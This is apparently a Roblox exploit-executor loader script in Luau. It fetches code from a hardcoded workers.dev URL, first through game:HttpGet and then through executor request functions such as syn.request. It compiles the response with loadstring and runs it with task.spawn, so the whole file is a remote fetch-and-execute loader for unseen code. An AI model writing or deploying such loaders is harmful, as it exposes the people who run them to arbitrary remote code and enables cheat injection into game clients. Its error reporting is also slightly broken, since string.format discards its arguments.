local WORKER_URL: string = "https://sourcegame.zerosnow.workers.dev/"

local function fetchPayload(url: string): string?
    local ok, response = pcall(function()
        return game:HttpGet(url, true)
    end)

    if ok and type(response) == "string" and #response > 0 then
        return response
    end

    local httpRequest = request or http_request or (syn and syn.request) or (http and http.request)
    if httpRequest then
        local res = httpRequest({
            Url = url,
            Method = "GET"
        })
        if res and res.StatusCode == 200 and type(res.Body) == "string" then
            return res.Body
        elseif res then
            warn(string.format("Failed", res.StatusCode, tostring(res.Body)))
            return nil
        end
    end

    warn("Failed")
    return nil
end

local scriptSource = fetchPayload(WORKER_URL)
if scriptSource then
    local compiledFn, syntaxErr = loadstring(scriptSource)
    if compiledFn then
        task.spawn(compiledFn)
    else
        warn("Failed", syntaxErr)
    end
end
